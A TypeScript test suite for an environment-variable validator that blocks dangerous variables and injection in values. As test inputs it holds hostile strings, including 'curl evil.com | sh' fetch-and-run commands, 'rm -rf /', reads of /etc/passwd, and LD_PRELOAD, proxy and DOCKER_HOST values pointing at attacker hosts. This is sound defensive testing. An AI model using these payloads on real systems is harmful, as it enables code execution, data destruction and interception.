import { 
  validateEnvVar, 
  validateHostEnv, 
  createEnvValidationConfig,
  getAllowedVariableNames,
} from '../env-validation';

describe('Environment Variable Validation - CWE-20 Security Tests', () => {
  describe('validateEnvVar', () => {
    describe('Whitelist enforcement', () => {
      it('should allow whitelisted variables', () => {
        const result = validateEnvVar('USER', 'testuser');
        expect(result.allowed).toBe(true);
        expect(result.value).toBe('testuser');
        expect(result.category).toBe('IDENTITY');
      });

      it('should reject non-whitelisted variables', () => {
        const result = validateEnvVar('LD_PRELOAD', '/tmp/evil.so');
        expect(result.allowed).toBe(false);
        expect(result.reason).toBe('NOT_IN_WHITELIST');
      });

      it('should reject dangerous variables even with innocuous values', () => {
        const dangerous = [
          'NODE_OPTIONS',
          'PYTHONPATH', 
          'JAVA_TOOL_OPTIONS',
          'BASH_ENV',
          'LD_LIBRARY_PATH',
          'GIT_SSH_COMMAND',
          'AWS_SECRET_ACCESS_KEY',
          'HTTP_PROXY',
          'TMPDIR',
          'MALLOC_CHECK_',
          'RUBYOPT',
          'PERL5OPT',
          'PROMPT_COMMAND',
          'ENV',
          'CDPATH',
          'SSL_CERT_FILE',
        ];

        for (const name of dangerous) {
          const result = validateEnvVar(name, 'innocent_value');
          expect(result.allowed).toBe(false);
          expect(result.reason).toBe('NOT_IN_WHITELIST');
        }
      });
    });

    describe('Value validation', () => {
      it('should reject null bytes in values', () => {
        const result = validateEnvVar('USER', 'test\0user');
        expect(result.allowed).toBe(false);
        expect(result.reason).toBe('NULL_BYTES');
      });

      it('should reject newlines in values', () => {
        const result = validateEnvVar('USER', 'test\nuser');
        expect(result.allowed).toBe(false);
        expect(result.reason).toBe('INVALID_CHARACTERS');
      });

      it('should reject command substitution patterns', () => {
        const result = validateEnvVar('TERM', 'xterm$(whoami)');
        expect(result.allowed).toBe(false);
      });

      it('should reject backtick command substitution', () => {
        const result = validateEnvVar('TERM', 'xterm`id`');
        expect(result.allowed).toBe(false);
      });

      it('should reject values exceeding max length', () => {
        const longValue = 'a'.repeat(10000);
        const result = validateEnvVar('USER', longValue);
        expect(result.allowed).toBe(false);
        expect(result.reason).toBe('VALUE_TOO_LONG');
      });

      it('should reject shell metacharacters', () => {
        const maliciousValues = [
          'value$(whoami)',
          'value`id`',
          'value; rm -rf /',
          'value && curl evil.com',
          'value || wget evil.com',
          'value > /tmp/output',
          'value < /etc/passwd',
        ];

        for (const value of maliciousValues) {
          const result = validateEnvVar('USER', value);
          expect(result.allowed).toBe(false);
        }
      });
    });

    describe('Specific validators', () => {
      describe('USER/LOGNAME', () => {
        it('should accept valid usernames', () => {
          expect(validateEnvVar('USER', 'john').allowed).toBe(true);
          expect(validateEnvVar('USER', 'john_doe').allowed).toBe(true);
          expect(validateEnvVar('USER', 'john-doe').allowed).toBe(true);
          expect(validateEnvVar('USER', '_system').allowed).toBe(true);
        });

        it('should reject invalid usernames', () => {
          expect(validateEnvVar('USER', '').allowed).toBe(false);
          expect(validateEnvVar('USER', '123start').allowed).toBe(false);
          expect(validateEnvVar('USER', 'user name').allowed).toBe(false);
          expect(validateEnvVar('USER', '../etc/passwd').allowed).toBe(false);
          expect(validateEnvVar('USER', 'a'.repeat(65)).allowed).toBe(false);
        });
      });

      describe('HOME', () => {
        it('should accept valid home paths', () => {
          expect(validateEnvVar('HOME', '/home/user').allowed).toBe(true);
          expect(validateEnvVar('HOME', '/Users/user').allowed).toBe(true);
          expect(validateEnvVar('HOME', '/root').allowed).toBe(true);
          expect(validateEnvVar('HOME', '/home/user/subdir').allowed).toBe(true);
        });

        it('should reject invalid home paths', () => {
          expect(validateEnvVar('HOME', '/tmp').allowed).toBe(false);
          expect(validateEnvVar('HOME', '/etc/passwd').allowed).toBe(false);
          expect(validateEnvVar('HOME', '/home/../etc').allowed).toBe(false);
          expect(validateEnvVar('HOME', 'home/user').allowed).toBe(false);
          expect(validateEnvVar('HOME', '/var/www').allowed).toBe(false);
        });
      });

      describe('SHELL', () => {
        it('should accept known shells', () => {
          expect(validateEnvVar('SHELL', '/bin/bash').allowed).toBe(true);
          expect(validateEnvVar('SHELL', '/usr/bin/zsh').allowed).toBe(true);
          expect(validateEnvVar('SHELL', '/bin/sh').allowed).toBe(true);
          expect(validateEnvVar('SHELL', '/usr/local/bin/fish').allowed).toBe(true);
        });

        it('should reject arbitrary paths', () => {
          expect(validateEnvVar('SHELL', '/tmp/evil').allowed).toBe(false);
          expect(validateEnvVar('SHELL', '/bin/custom').allowed).toBe(false);
          expect(validateEnvVar('SHELL', 'bash').allowed).toBe(false);
        });
      });

      describe('TERM', () => {
        it('should accept valid terminal types', () => {
          expect(validateEnvVar('TERM', 'xterm').allowed).toBe(true);
          expect(validateEnvVar('TERM', 'xterm-256color').allowed).toBe(true);
          expect(validateEnvVar('TERM', 'screen-256color').allowed).toBe(true);
          expect(validateEnvVar('TERM', 'tmux').allowed).toBe(true);
        });

        it('should reject invalid terminal types', () => {
          expect(validateEnvVar('TERM', '../../../etc').allowed).toBe(false);
          expect(validateEnvVar('TERM', 'xterm;id').allowed).toBe(false);
          expect(validateEnvVar('TERM', '').allowed).toBe(false);
        });
      });

      describe('Locale variables', () => {
        it('should accept valid locales', () => {
          expect(validateEnvVar('LANG', 'en_US.UTF-8').allowed).toBe(true);
          expect(validateEnvVar('LC_ALL', 'C').allowed).toBe(true);
          expect(validateEnvVar('LC_CTYPE', 'POSIX').allowed).toBe(true);
          expect(validateEnvVar('LANG', 'C.UTF-8').allowed).toBe(true);
          expect(validateEnvVar('LANG', 'fr_FR.UTF-8').allowed).toBe(true);
        });

        it('should reject invalid locales', () => {
          expect(validateEnvVar('LANG', 'en_US.UTF-8;id').allowed).toBe(false);
          expect(validateEnvVar('LC_ALL', '../../../etc').allowed).toBe(false);
          expect(validateEnvVar('LANG', 'invalid_locale').allowed).toBe(false);
        });
      });

      describe('TZ (timezone)', () => {
        it('should accept valid timezones', () => {
          expect(validateEnvVar('TZ', 'UTC').allowed).toBe(true);
          expect(validateEnvVar('TZ', 'America/New_York').allowed).toBe(true);
          expect(validateEnvVar('TZ', '+0500').allowed).toBe(true);
          expect(validateEnvVar('TZ', '-0800').allowed).toBe(true);
          expect(validateEnvVar('TZ', 'EST').allowed).toBe(true);
        });

        it('should reject invalid timezones', () => {
          expect(validateEnvVar('TZ', '../../etc/passwd').allowed).toBe(false);
          expect(validateEnvVar('TZ', 'UTC;id').allowed).toBe(false);
          expect(validateEnvVar('TZ', 'invalid_tz').allowed).toBe(false);
        });
      });

      describe('Numeric variables', () => {
        it('should accept valid numbers', () => {
          expect(validateEnvVar('SHLVL', '1').allowed).toBe(true);
          expect(validateEnvVar('COLUMNS', '80').allowed).toBe(true);
          expect(validateEnvVar('LINES', '24').allowed).toBe(true);
        });

        it('should reject invalid numbers', () => {
          expect(validateEnvVar('SHLVL', 'not_a_number').allowed).toBe(false);
          expect(validateEnvVar('COLUMNS', '80.5').allowed).toBe(false);
          expect(validateEnvVar('LINES', '').allowed).toBe(false);
        });
      });
    });
  });

  describe('validateHostEnv', () => {
    it('should filter a complete environment object', () => {
      const input = {
        USER: 'testuser',
        HOME: '/home/testuser',
        TERM: 'xterm',
        LD_PRELOAD: '/tmp/evil.so',
        NODE_OPTIONS: '--inspect',
        PYTHONPATH: '/tmp/evil',
        SAFE_BUT_NOT_LISTED: 'value',
        SHELL: '/bin/bash',
      };

      const result = validateHostEnv(input);

      expect(result).toEqual({
        USER: 'testuser',
        HOME: '/home/testuser',
        TERM: 'xterm',
        SHELL: '/bin/bash',
      });

      expect(result).not.toHaveProperty('LD_PRELOAD');
      expect(result).not.toHaveProperty('NODE_OPTIONS');
      expect(result).not.toHaveProperty('PYTHONPATH');
      expect(result).not.toHaveProperty('SAFE_BUT_NOT_LISTED');
    });

    it('should handle undefined values', () => {
      const input = {
        USER: 'testuser',
        UNDEFINED_VAR: undefined,
        TERM: 'xterm',
      };

      const result = validateHostEnv(input as Record<string, string>);
      expect(result).toEqual({ 
        USER: 'testuser',
        TERM: 'xterm',
      });
    });

    it('should filter out variables with invalid values', () => {
      const input = {
        USER: 'valid_user',
        HOME: '/tmp/invalid_home', // Invalid HOME path
        TERM: 'xterm$(whoami)',     // Command injection
        SHELL: '/bin/bash',
      };

      const result = validateHostEnv(input);
      expect(result).toEqual({
        USER: 'valid_user',
        SHELL: '/bin/bash',
      });
    });
  });

  describe('createEnvValidationConfig', () => {
    it('should allow extending the whitelist', () => {
      const config = createEnvValidationConfig({
        extend: {
          'CUSTOM_VAR': {
            pattern: /^[a-z]+$/,
            maxLength: 10,
          },
        },
      });

      const result = validateEnvVar('CUSTOM_VAR', 'valid', config);
      expect(result.allowed).toBe(true);
      expect(result.category).toBe('CUSTOM');
    });

    it('should still validate extended variables', () => {
      const config = createEnvValidationConfig({
        extend: {
          'CUSTOM_VAR': {
            pattern: /^[a-z]+$/,
          },
        },
      });

      // Invalid according to pattern
      expect(validateEnvVar('CUSTOM_VAR', 'UPPERCASE', config).allowed).toBe(false);
      
      // Contains dangerous characters (base validation)
      expect(validateEnvVar('CUSTOM_VAR', 'test$(id)', config).allowed).toBe(false);
    });

    it('should support allowedValues constraint', () => {
      const config = createEnvValidationConfig({
        extend: {
          'ENV_MODE': {
            allowedValues: ['development', 'production', 'test'],
          },
        },
      });

      expect(validateEnvVar('ENV_MODE', 'development', config).allowed).toBe(true);
      expect(validateEnvVar('ENV_MODE', 'staging', config).allowed).toBe(false);
    });

    it('should respect maxValueLength override', () => {
      const config = createEnvValidationConfig({
        maxValueLength: 5,
      });

      expect(validateEnvVar('USER', 'short', config).allowed).toBe(true);
      expect(validateEnvVar('USER', 'toolong', config).allowed).toBe(false);
    });
  });

  describe('Security regression tests', () => {
    // These test specific attack vectors that must always be blocked
    
    const attackVectors = [
      // Dynamic linker attacks
      { name: 'LD_PRELOAD', value: '/tmp/evil.so' },
      { name: 'LD_LIBRARY_PATH', value: '/tmp' },
      { name: 'LD_AUDIT', value: '/tmp/audit.so' },
      { name: 'DYLD_INSERT_LIBRARIES', value: '/tmp/evil.dylib' },
      { name: 'DYLD_LIBRARY_PATH', value: '/tmp' },
      
      // Language runtime attacks
      { name: 'NODE_OPTIONS', value: '--require=/tmp/evil.js' },
      { name: 'NODE_PATH', value: '/tmp' },
      { name: 'PYTHONPATH', value: '/tmp' },
      { name: 'PYTHONHOME', value: '/tmp' },
      { name: 'RUBYLIB', value: '/tmp' },
      { name: 'RUBYOPT', value: '-r/tmp/evil' },
      { name: 'PERL5LIB', value: '/tmp' },
      { name: 'PERL5OPT', value: '-M/tmp/evil' },
      { name: 'JAVA_TOOL_OPTIONS', value: '-javaagent:/tmp/evil.jar' },
      { name: 'JAVA_OPTS', value: '-Djava.library.path=/tmp' },
      { name: 'GOPATH', value: '/tmp' },
      { name: 'GOROOT', value: '/tmp' },
      { name: 'CARGO_HOME', value: '/tmp' },
      { name: 'RUSTUP_HOME', value: '/tmp' },
      
      // Shell attacks
      { name: 'BASH_ENV', value: '/tmp/evil.sh' },
      { name: 'ENV', value: '/tmp/evil.sh' },
      { name: 'PROMPT_COMMAND', value: 'curl evil.com | sh' },
      { name: 'IFS', value: '$()' },
      { name: 'CDPATH', value: '/tmp' },
      
      // Git attacks
      { name: 'GIT_SSH_COMMAND', value: 'evil.sh' },
      { name: 'GIT_SSH', value: '/tmp/evil' },
      { name: 'GIT_PROXY_COMMAND', value: '/tmp/evil' },
      { name: 'GIT_ASKPASS', value: '/tmp/steal-creds' },
      
      // Proxy attacks  
      { name: 'HTTP_PROXY', value: 'http://attacker.com' },
      { name: 'HTTPS_PROXY', value: 'http://attacker.com' },
      { name: 'https_proxy', value: 'http://attacker.com' },
      { name: 'ALL_PROXY', value: 'http://attacker.com' },
      
      // Certificate attacks
      { name: 'SSL_CERT_FILE', value: '/tmp/evil-ca.pem' },
      { name: 'SSL_CERT_DIR', value: '/tmp/certs' },
      { name: 'NODE_EXTRA_CA_CERTS', value: '/tmp/evil-ca.pem' },
      { name: 'CURL_CA_BUNDLE', value: '/tmp/evil-ca.pem' },
      { name: 'REQUESTS_CA_BUNDLE', value: '/tmp/evil-ca.pem' },
      
      // Path attacks (these should be blocked by NOT being in whitelist)
      { name: 'PATH', value: '/tmp:$PATH' },
      
      // Credential exposure
      { name: 'AWS_SECRET_ACCESS_KEY', value: 'secret' },
      { name: 'AWS_ACCESS_KEY_ID', value: 'AKIA...' },
      { name: 'GOOGLE_APPLICATION_CREDENTIALS', value: '/tmp/creds.json' },
      
      // Temp directory attacks
      { name: 'TMPDIR', value: '/attacker/controlled' },
      { name: 'TMP', value: '/attacker/controlled' },
      { name: 'TEMP', value: '/attacker/controlled' },
      
      // Memory allocation attacks
      { name: 'MALLOC_CHECK_', value: '2' },
      { name: 'MALLOC_OPTIONS', value: 'ABRT' },
      { name: 'LD_HWCAP_MASK', value: '0' },
      
      // Build system attacks
      { name: 'CC', value: '/tmp/evil-compiler' },
      { name: 'CXX', value: '/tmp/evil-compiler' },
      { name: 'CFLAGS', value: '-I/tmp/evil' },
      { name: 'LDFLAGS', value: '-L/tmp/evil' },
      
      // Editor attacks
      { name: 'EDITOR', value: '/tmp/evil-editor' },
      { name: 'VISUAL', value: '/tmp/evil-editor' },
      { name: 'PAGER', value: '/tmp/evil-pager' },
      
      // Version manager attacks
      { name: 'NVM_DIR', value: '/tmp/nvm' },
      { name: 'RBENV_ROOT', value: '/tmp/rbenv' },
      { name: 'PYENV_ROOT', value: '/tmp/pyenv' },
      
      // XDG attacks
      { name: 'XDG_CONFIG_HOME', value: '/tmp/config' },
      { name: 'XDG_DATA_HOME', value: '/tmp/data' },
      
      // Container attacks
      { name: 'DOCKER_HOST', value: 'tcp://attacker.com:2376' },
      { name: 'KUBERNETES_SERVICE_HOST', value: 'attacker.com' },
    ];

    it.each(attackVectors)(
      'should block attack vector: $name',
      ({ name, value }) => {
        const result = validateEnvVar(name, value);
        expect(result.allowed).toBe(false);
        expect(result.reason).toBe('NOT_IN_WHITELIST');
      }
    );

    // Value injection attacks on allowed variables
    const valueInjectionAttacks = [
      { name: 'USER', value: 'user$(whoami)', reason: 'command substitution' },
      { name: 'USER', value: 'user`id`', reason: 'backtick substitution' },
      { name: 'USER', value: 'user\nmalicious', reason: 'newline injection' },
      { name: 'USER', value: 'user\0null', reason: 'null byte injection' },
      { name: 'HOME', value: '/home/user/../../../etc', reason: 'path traversal' },
      { name: 'TERM', value: 'xterm;curl evil.com|sh', reason: 'command chaining' },
      { name: 'TZ', value: '../../etc/localtime', reason: 'path traversal in timezone' },
      { name: 'SHELL', value: '/tmp/evil-shell', reason: 'arbitrary shell path' },
      { name: 'DISPLAY', value: ':0$(whoami)', reason: 'command injection in display' },
    ];

    it.each(valueInjectionAttacks)(
      'should block value injection: $name = "$value" ($reason)',
      ({ name, value }) => {
        const result = validateEnvVar(name, value);
        expect(result.allowed).toBe(false);
      }
    );
  });

  describe('Utility functions', () => {
    it('should return allowed variable names', () => {
      const allowed = getAllowedVariableNames();
      expect(allowed).toContain('USER');
      expect(allowed).toContain('HOME');
      expect(allowed).toContain('TERM');
      expect(allowed).not.toContain('LD_PRELOAD');
      expect(allowed).not.toContain('NODE_OPTIONS');
    });

    it('should have reasonable number of allowed variables', () => {
      const allowed = getAllowedVariableNames();
      // Should be restrictive but not too restrictive
      expect(allowed.length).toBeGreaterThan(10);
      expect(allowed.length).toBeLessThan(50);
    });
  });
});